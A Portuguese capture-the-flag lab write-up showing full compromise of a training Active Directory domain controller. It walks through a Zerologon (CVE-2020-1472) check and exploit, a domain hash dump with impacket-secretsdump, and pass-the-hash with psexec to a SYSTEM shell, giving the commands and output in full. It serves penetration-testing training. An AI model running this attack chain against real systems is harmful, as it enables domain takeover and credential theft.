# Maq179 - Active Directory — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.179` (`SERVER2016` / domínio `CEH.com`)
- **Data:** 21/01/2026 *(timestamp Kerberos: `2026-01-22 02:04:44Z`)*

---

## 1. Reconhecimento e Varredura

Máquina utilizada na aula de Active Directory. Executei o `nmap`:

```bash
nmap -sSV 192.168.10.179
```

```text
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-01-22 02:04:44Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: CEH.com)
445/tcp  open  microsoft-ds  Microsoft Windows Server 2008 R2 - 2012 microsoft-ds (workgroup: CEH)
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: CEH.com)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: SERVER2016; OS: Windows
```

Pela porta `389` (LDAP) e `88` (Kerberos), confirmei tratar-se de um **Controlador de Domínio (AD)**.

## 2. Teste e Exploração (Zerologon — CVE-2020-1472)

Testei se o servidor era vulnerável ao **Zerologon** com o script de verificação da SecuraBV:

```bash
python3 cve-2020-1472-exploit.py SERVER2016 192.168.10.179
```

```text
Success! DC can be fully compromised by a Zerologon attack.
```

Confirmada a vulnerabilidade, utilizei o módulo auxiliar do Metasploit para zerar a senha da conta de máquina `SERVER2016$`:

```text
use auxiliary/admin/dcerpc/cve_2020_1472_zerologon
set NBNAME SERVER2016
set RHOSTS 192.168.10.179
run
```

```text
[+] 192.168.10.179: - Successfully authenticated
[+] 192.168.10.179: - Successfully set the machine account (SERVER2016$) password to: aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 (empty)
```

## 3. Dump de Credenciais e Pass-the-Hash

Com a senha da conta de máquina vazia, extraí os hashes do domínio usando `impacket-secretsdump`:

```bash
impacket-secretsdump -just-dc CEH/SERVER2016\$@192.168.10.179
```

Entre os usuários obtidos (`Administrator`, `krbtgt`, `jason`, `martin`, `sheila`), utilizei o hash NTLM do usuário `jason` para realizar **Pass-the-Hash** via SMB (`psexec`):

```bash
impacket-psexec jason@192.168.10.179 -hashes aad3b435b51404eeaad3b435b51404ee:2d20d252a479f485cdf5e171d93985bf
```

O acesso retornou diretamente uma shell `NT AUTHORITY\SYSTEM`.

## 4. Captura da Flag

- **Flag:** `<FLAG_REDACTED>`
